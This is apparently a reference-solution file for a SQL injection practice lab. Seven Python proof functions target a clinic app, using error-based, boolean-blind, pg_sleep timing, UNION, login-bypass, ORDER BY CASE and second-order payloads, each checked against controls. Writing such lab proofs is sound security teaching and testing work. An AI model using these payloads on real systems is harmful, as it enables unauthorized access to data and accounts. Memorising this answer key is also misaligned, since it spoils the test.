"""Reference proofs for SQLI-01 to SQLI-07. They only show a difference and never copy data."""

import time
import uuid

from practice_app.proofs.target import Outcome, Proof, Target

_ROUNDS = (True, False, False, True, True, False)  # each condition three times, in mixed order


def sqli_01(t: Target) -> Outcome:
    path, token = t.names.path("doctors"), t.sign_in("nurse_north")
    broken = t.get(path, token, clinic="NORTH'")
    escaped = t.get(path, token, clinic="NORTH''")
    normal = t.get(path, token, clinic="NORTH")
    proven = broken.status_code == 500 and "unterminated" in broken.text
    control = escaped.status_code == 200 and bool(normal.json())
    return Outcome(proven, control, str(broken.status_code))


def sqli_02(t: Target) -> Outcome:
    path, token = t.names.path("clinics") + "/exists", t.sign_in("nurse_north")

    def ask(code: str) -> bool:
        return t.get(path, token, code=code).raise_for_status().json()["exists"]

    answers = [ask(f"NORTH' AND '1'='{1 if true else 2}") for true in _ROUNDS]
    return Outcome(answers == list(_ROUNDS), ask("NORTH") and not ask("NOWHERE"), str(answers))


def sqli_03(t: Target) -> Outcome:
    path, token = t.names.path("availability"), t.sign_in("nurse_north")

    def seconds(value: str) -> float:
        start = time.perf_counter()
        t.get(path, token, clinic=value).raise_for_status()
        return time.perf_counter() - start

    def delayed(delay: float) -> float:
        return seconds(f"NORTH' AND (SELECT 1 FROM pg_sleep({delay})) = 1 AND '1'='1")

    baseline = max(seconds("NORTH") for _ in range(3))
    none, short, long = delayed(0), delayed(0.5), delayed(1)
    proven = 0.4 < short - none < 0.9 and 0.4 < long - short < 0.9
    return Outcome(proven, baseline < 0.4, f"{none:.2f} {short:.2f} {long:.2f}")


def sqli_04(t: Target) -> Outcome:
    path, token = t.names.path("directory"), t.sign_in("nurse_north")
    marker = f"marker-{uuid.uuid4().hex[:8]}"
    injected = t.get(path, token, q=f"zzz' UNION SELECT 0, '{marker}', 'constant' -- ")
    plain = t.get(path, token, q=marker)
    normal = t.get(path, token, q="a")
    control = marker not in plain.text and bool(normal.json())
    return Outcome(marker in injected.text, control, str(injected.status_code))


def sqli_05(t: Target) -> Outcome:
    account, route = t.accounts["nurse_north"], "/auth/staff-login"

    def attempt(username: str, password: str) -> str | None:
        reply = t.http.post(route, json={"username": username, "password": password})
        return reply.json().get("access_token")

    token = attempt(f"{account.username}' -- ", "wrong")
    wrong = attempt(account.username, "wrong")
    right = attempt(account.username, account.password)
    proven = token is not None and (
        t.get(t.names.path("me"), token).json()["id"] == t.user_ids["nurse_north"]
    )
    return Outcome(proven, wrong is None and right is not None)


def sqli_06(t: Target) -> Outcome:
    path, token = t.names.path("appointments"), t.sign_in("nurse_north")

    def order(sort: str) -> list[int]:
        reply = t.get(path, token, sort=sort)
        return [row["id"] for row in reply.json()] if reply.status_code == 200 else []

    normal = order("id")
    results = [order(f"(CASE WHEN 1={1 if true else 2} THEN id ELSE -id END)") for true in _ROUNDS]
    expected = [normal if true else normal[::-1] for true in _ROUNDS]
    return Outcome(results == expected, len(normal) > 1)


def sqli_07(t: Target) -> Outcome:
    me, label, token = t.names.path("me"), t.names.field("label"), t.sign_in("nurse_north")

    def count(value: str) -> int:
        t.call("PATCH", me, token, json={label: value}).raise_for_status()
        return t.get(f"{me}/colleagues", token).raise_for_status().json()["count"]

    true, false = count("x' OR '1'='1"), count("x' AND '1'='2")
    plain = count(f"marker-{uuid.uuid4().hex[:8]}")
    t.call("PATCH", me, token, json={label: ""}).raise_for_status()
    return Outcome(true > 1 and false == 0, plain == 1, f"true={true} false={false}")


PROOFS: dict[str, Proof] = {
    "SQLI-01": sqli_01, "SQLI-02": sqli_02, "SQLI-03": sqli_03, "SQLI-04": sqli_04,
    "SQLI-05": sqli_05, "SQLI-06": sqli_06, "SQLI-07": sqli_07,
}  # fmt: skip
